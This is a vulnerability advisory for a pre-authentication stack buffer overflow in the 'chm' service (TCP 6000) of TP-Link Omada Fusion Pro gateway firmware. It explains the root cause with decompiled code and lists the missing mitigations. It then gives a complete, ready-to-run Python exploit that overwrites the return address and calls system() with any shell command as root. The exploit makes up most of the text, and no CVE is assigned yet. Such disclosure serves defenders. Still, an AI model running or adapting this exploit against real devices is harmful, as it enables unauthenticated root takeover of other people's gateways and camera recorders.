# TP-Link Omada Fusion Pro Stack-based Buffer Overflow Leads to Pre-auth Root RCE

A stack-based buffer overflow exists in the chm service's SLP long-connection server on TCP port 6000. It allows an unauthenticated attacker on the LAN to overwrite the saved return address with an oversized Content-Type header, thus leading to Remote Code Execution as root.

| | |
|---|---|
| Product | Omada Fusion Pro 2.5G (UN) V1.0 all-in-one gateway + VMS/NVR |
| Firmware | Fusion Pro 2.5G(UN)_V1_4.0.3 Build 20261106 and all previous versions [Download](https://support.omadanetworks.com/fr/download/firmware/fusion-pro-2.5g/)|
| Component | `/usr/bin/chm` |
| Service | SLP "long connection" server, **TCP 6000, bound `0.0.0.0`** |
| Prerequisites | A TCP socket on the LAN. No credentials, no TLS, no adoption, no admin action. |
| Impact | Remote Code Execution as Root |
| CVE ID | Not assigned yet |

## Root cause

`lc_msg_parse_head()` (`0x586884`) passes the **source length** to `strlcpy` instead of
the destination capacity, for two 16-byte stack buffers:

```c
char msg_type[16];
char msg_len [16];
...
pcVar3 = strstr(pcVar3, "Content-Type:") + 0xd;
pcVar4 = strstr(pcVar3, "\r\n");
strlcpy(msg_type, pcVar3, (size_t)(pcVar4 + (1 - (long)pcVar3)));   /* len + 1 */
...
pcVar3 = strstr(pcVar4, "Content-Length:") + 0xf;
pcVar4 = strstr(pcVar3, "\r\n");
strlcpy(msg_len,  pcVar3, (size_t)(pcVar4 + (1 - (long)pcVar3)));   /* len + 1 */
```

`strlcpy` writes up to `size - 1` bytes plus a NUL, so an attacker-chosen field length
overflows both buffers by an arbitrary amount.

### Why it is pre-auth and unencrypted

`lc_accept_client()` (`0x589e4c`) puts every new connection in the plaintext state:

```c
ln->ssl = (SSL *)0x0;
ln->spake.status = SPAKE_STAP_0;
ln->lc_status = LC_ST_SPAKE;
```

and `lc_msg_handle()` (`0x589a64`) therefore reads with bare `recv()`, parsing the
header **before** any message dispatch — so before `lc_digest_auth`, `lc_process_spake2`
or `lc_slp_auth` ever run:

```c
if (ln->lc_status == LC_ST_SPAKE) recv(ln->listen_fd, ...);   /* no TLS */
else                              lc_ssl_read(ln->ssl, ...);
...
while (ln->recv_buf_head < ln->recv_buf_tail) {
    lc_msg_parse_head(ln);            /* <-- overflow, pre-auth */
    ... lc_process_declaration / _request / _spake2 ...
}
```

### Missing mitigations in `chm`

| Mitigation | Present | Evidence |
|---|---|---|
| PIE / image ASLR | **No** | `Type: EXEC`, entry `0x458060` |
| Stack canary | **No** | 0 `__stack_chk*` symbols |
| RELRO | **No** | no `GNU_RELRO` segment |
| BIND_NOW | **No** | absent from `.dynamic` |
| FORTIFY | **No** | no `__*_chk` symbols |
| PAC / BTI | **No** | 0 `paciasp`/`autiasp`/`bti` in 609k disassembled lines |
| NX | Yes | `GNU_STACK ... RW` |

The absent canary is why the saved link register reaches `ret` unchecked.

## Exploit

```Python
#!/usr/bin/env python3
"""
F2 - TP-Link Omada Fusion Pro: unauthenticated remote root RCE in `chm` (TCP 6000).

A stack buffer overflow in lc_msg_parse_head() is reached before any authentication
and over plaintext, giving exact control of the saved link register. A gadget inside
chm itself turns that into system() with attacker-controlled text, so no libc address,
no info leak and no ASLR defeat are involved.

    Target firmware: Fusion Pro 2.5G(UN)_V1_4.0.3 Build 20261106
    Service: SLP "long connection" server, TCP 6000, bound 0.0.0.0 by default

The gadget address is build-specific. For other builds, find the equivalent
`add x0, sp, #imm ; bl <system@plt>` pair (see README) and pass --gadget/--sp-off.

Usage:
    ./exploit.py 192.168.0.1 'id > /tmp/pwned'
    ./exploit.py 192.168.0.1 'id > /tmp/pwned' --write payload.bin --dry-run

Authorised security testing only.
"""

import argparse
import socket
import sys

# 0x513c44 in arp_request_send_timerfunc:
#     513c44:  add  x0, sp, #0x258 rsp-0x258
#     513c48:  bl   457400 <system@plt>
DEFAULT_GADGET = 0x513C44
DEFAULT_SP_OFF = 0x258      # the #imm in the gadget's `add x0, sp, #imm`

# Offsets of the saved registers measured from the first byte AFTER "Content-Type:"
# (frame layout: msg_type[16], msg_len[16], saved x29, saved x30).
OFF_X29 = 32
OFF_X30 = 40

# Where x0 lands inside the command tile. Measured, not estimated: at the hijacked
# branch x0 - sp is exactly the gadget's #imm (600), and the tile's first byte sits
# 72 bytes BELOW that sp, so x0 points TILE_BASE_BELOW_SP + sp_off bytes into the tile.
#   x0 = 0xffffb7bfe468  sp = 0xffffb7bfe210  x0-sp = 600
#   string at x0: "ut/i039\nid>/output/i040\n..."   (mid-way through unit 39 of 17 bytes
#                                                    => 39*17 + 9 = 672 = 600 + 72)
# The tile must therefore extend well past this offset, or system() receives only a
# truncated fragment and silently does nothing.
TILE_BASE_BELOW_SP = 72


def header(value: bytes) -> bytes:
    """One parser 'header'. An unrecognised Content-Type makes lc_msg_parse_head()
    recurse, which is what gives us a fresh stack frame per header."""
    return b"--start-boundary--\r\nContent-Type:" + value + b"\r\n"


def build(command: str, gadget: int = DEFAULT_GADGET, tile_len: int = None,
          sp_off: int = DEFAULT_SP_OFF) -> bytes:
    """Build the single message that achieves code execution.

    Frame A carries the command text and tiles the stack region that later becomes
    sp+sp_off.  Frame B overwrites only its own saved x30 with the gadget, so it does
    not disturb frame A.  Both Content-Type values are mov, so both recurse;
    the innermost call returns and frame B's epilogue branches to the gadget.

    tile_len must leave room for several *complete* commands after the landing point
    at ~sp_off, because the string is NUL-terminated at the end of the tile. Too short
    a tile and system() receives only a truncated fragment and silently does nothing,
    so by default it is sized from the command length rather than fixed.
    """
    # Commands are separated by a bare newline, NOT ';'.
    #  - repeated ';' produces ';;', a POSIX sh syntax error, and the shell then
    #    rejects the whole string even though the gadget is reached correctly;
    #  - a leading ';' is also a syntax error.
    # Newlines repeat harmlessly and make the payload landing-tolerant: wherever x0
    # points, a partial token is just one failed command, then \n, then valid ones.
    # Safe for the parser, which delimits the value on "\r\n" (no '\r' appears here).
    unit = command.encode() + b"\n"
    if b"\r" in unit or b"\x00" in unit:
        raise ValueError("command must not contain CR or NUL")

    landing = sp_off + TILE_BASE_BELOW_SP          # 672 with the default gadget

    # Leading spaces so a command boundary falls exactly on the landing point. Without
    # this x0 lands mid-command and the shell runs the tail of one as a bogus first
    # token (e.g. "sh: /poc_ok: not found") before reaching the whole commands. Purely
    # cosmetic - the payload works either way - but the stray error reads like failure.
    # The prefix sits before the landing point, so its contents are never executed.
    prefix = b" " * (landing % len(unit))

    # Trailing run of spaces so the tile never ends mid-command: the final line is
    # then blank rather than a truncated command, which would otherwise execute as a
    # garbled extra (e.g. 'id>/output/t76' from a 't766' payload).
    pad = 64
    if tile_len is None:
        # whole commands must extend past the landing point with room to spare
        tile_len = max(1024, landing + 6 * len(unit) + pad + len(prefix))
    reps = max(1, (tile_len - pad - len(prefix)) // len(unit))
    tile = prefix + unit * reps
    if len(tile) <= landing:
        raise ValueError(
            "tile too short: commands end at %d but x0 lands at %d - raise --tile-len"
            % (len(tile), landing))
    tile += b" " * max(0, tile_len - len(tile))

    # x30 = gadget: write its low 3 bytes, strlcpy's own NUL terminator supplies
    # byte 3, and bytes 4-7 of the slot are already zero because the slot previously
    # held a code address. That yields the full 8-byte value with no NUL in our data.
    if gadget >> 24:
        raise ValueError("gadget must fit in 3 bytes for the NUL-free write")
    ctl = b"A" * OFF_X30 + gadget.to_bytes(3, "little")

    for part in (tile, ctl):
        assert b"\x00" not in part and b"\r" not in part, "payload must be NUL/CR-free"

    return header(tile) + header(ctl) + b"--end-boundary--\r\n"


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("host", help="target IP (the NVR/gateway)")
    ap.add_argument("command", help="shell command to run as root")
    ap.add_argument("-p", "--port", type=int, default=6000)
    ap.add_argument("--gadget", type=lambda v: int(v, 0), default=DEFAULT_GADGET,
                    help="address of 'add x0, sp, #imm ; bl system' (default 0x513c44)")
    ap.add_argument("--tile-len", type=int, default=None,
                    help="bytes of repeated command text (default: sized from the "
                         "command so whole copies follow the landing point)")
    ap.add_argument("--sp-off", type=lambda v: int(v, 0), default=DEFAULT_SP_OFF,
                    help="the #imm in the gadget's 'add x0, sp, #imm' (default 0x258)")
    ap.add_argument("--write", metavar="FILE", help="also save the payload to FILE")
    ap.add_argument("--dry-run", action="store_true", help="build only, do not connect")
    args = ap.parse_args()

    command = args.command

    try:
        payload = build(command, args.gadget, args.tile_len, args.sp_off)
    except ValueError as exc:
        print("[!] %s" % exc, file=sys.stderr)
        return 2
    print("[*] payload: %d bytes, gadget 0x%x, command %r"
          % (len(payload), args.gadget, command))

    # Easy mistake against the emulated target: its /tmp is a private tmpfs thrown
    # away with the overlay, so output written there is unreadable afterwards. Only
    # /output is bind-mounted back to the host (run-target.sh -> ./loot).
    if "/tmp/" in command and "/output/" not in command:
        print("[!] note: on the emulated target /tmp is discarded when it stops.\n"
              "[!]       write to /output instead to read the result on the host:\n"
              "[!]         %s" % command.replace("/tmp/", "/output/"))

    if args.write:
        with open(args.write, "wb") as fh:
            fh.write(payload)
        print("[*] wrote %s" % args.write)

    if args.dry_run:
        return 0

    print("[*] connecting to %s:%d" % (args.host, args.port))
    try:
        with socket.create_connection((args.host, args.port), timeout=10) as s:
            s.sendall(payload)
            # chm answers an anonymous client with its own ALG_Ver handshake; the
            # connection then dies when the hijacked path faults after system().
            s.settimeout(5)
            try:
                banner = s.recv(512)
                if banner:
                    print("[*] service replied %d bytes (pre-auth handshake)" % len(banner))
            except (socket.timeout, OSError):
                pass
    except OSError as exc:
        print("[!] connection failed: %s" % exc, file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

Usage:
```sh
./exploit.py <target-ip> '<shell command>'

# build the payload without sending it
./exploit.py 192.168.0.1 'id > /tmp/pwned' --write payload.bin --dry-run
```

![Exploit Output](../resources/imgs/TP-Link/OmadaRCEExploit.png)
